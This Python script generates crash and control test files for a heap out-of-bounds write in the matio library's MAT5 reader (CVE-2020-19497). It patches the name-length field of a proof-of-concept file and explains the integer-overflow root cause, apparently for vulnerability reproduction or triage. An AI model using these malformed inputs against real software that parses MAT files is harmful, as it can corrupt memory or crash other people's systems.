#!/usr/bin/env python3
"""Generate MAT5 probe files for matio.cve-2020-19497 (Mat_VarReadNextInfo5).

Usage: python3 vrni5_make_cases.py POC_BASE OUTDIR

POC_BASE is the dataset testcase PoC_segv_Mat_VarReadNextInfo5 (172 bytes).
Each case is the PoC with the 4-byte big-endian name-length field `len`
(buf[1], file offset 164) overwritten, and 64 zero bytes appended so the
subsequent name-data fread can supply a moderate len_pad. The parse reaches
the uncompressed MAT_T_MATRIX name tag in Mat_VarReadNextInfo5 (src/mat5.c)
with buf[0]==MAT_T_INT8 and this len. The reader computes
len_pad = (len % 8 == 0) ? len : len + 8 - (len % 8), allocates
malloc(len_pad + 1), freads len_pad bytes, and writes name[len] = '\\0'.
The out-of-bounds write happens exactly when the pad addition overflows
uint32, i.e. len % 8 != 0 and len + 8 - (len % 8) > UINT32_MAX, so that
len_pad < len and name[len] is past the allocation.

The case name encodes the intent; the trailing _n<digits> is stripped by
render_cases_table.py to form the case group.
"""
import struct
import sys
from pathlib import Path

LEN_OFF = 164          # file offset of buf[1] (big-endian name length)
APPEND = b"\x00" * 64  # name-data bytes so a moderate len_pad fread succeeds

# (case name, len value). Overflow iff len % 8 != 0 and len + 8 - (len%8) > 2**32-1.
CASES = [
    ("poc", 0xFFFFFFFF),        # dataset PoC len, r=7, overflow -> crash on base
    ("ovf_min", 0xFFFFFFF9),    # smallest overflowing len, r=1 -> crash
    ("ovf_fc", 0xFFFFFFFC),     # r=4, overflow -> crash
    ("ovf_fe", 0xFFFFFFFE),     # r=6, overflow -> crash
    ("bnd_f8", 0xFFFFFFF8),     # r=0, len_pad=len, no pad overflow -> safe boundary
    ("valid0", 0),              # len_pad=0, name[0] in malloc(1) -> in-bounds write
    ("valid5", 5),              # r=5, len_pad=8, name[5] in malloc(9) -> safe
    ("valid8", 8),              # r=0, len_pad=8, name[8] in malloc(9) -> safe
    ("valid16", 16),            # r=0, len_pad=16, name[16] in malloc(17) -> safe
    ("valid64", 64),            # r=0, len_pad=64, name[64] in malloc(65) -> safe
]


def main():
    poc = Path(sys.argv[1]).read_bytes()
    outdir = Path(sys.argv[2])
    outdir.mkdir(parents=True, exist_ok=True)
    assert len(poc) == 172, f"unexpected PoC size {len(poc)}"
    for name, lenval in CASES:
        b = bytearray(poc)
        b[LEN_OFF:LEN_OFF + 4] = struct.pack(">I", lenval)
        data = bytes(b) + APPEND
        (outdir / name).write_bytes(data)
    print(f"wrote {len(CASES)} cases to {outdir}")
    for name, lenval in CASES:
        r = lenval % 8
        ovf = (r != 0) and (lenval + 8 - r > 0xFFFFFFFF)
        print(f"{name}\tlen=0x{lenval:08x}\tr={r}\toverflow={int(ovf)}")


if __name__ == "__main__":
    main()
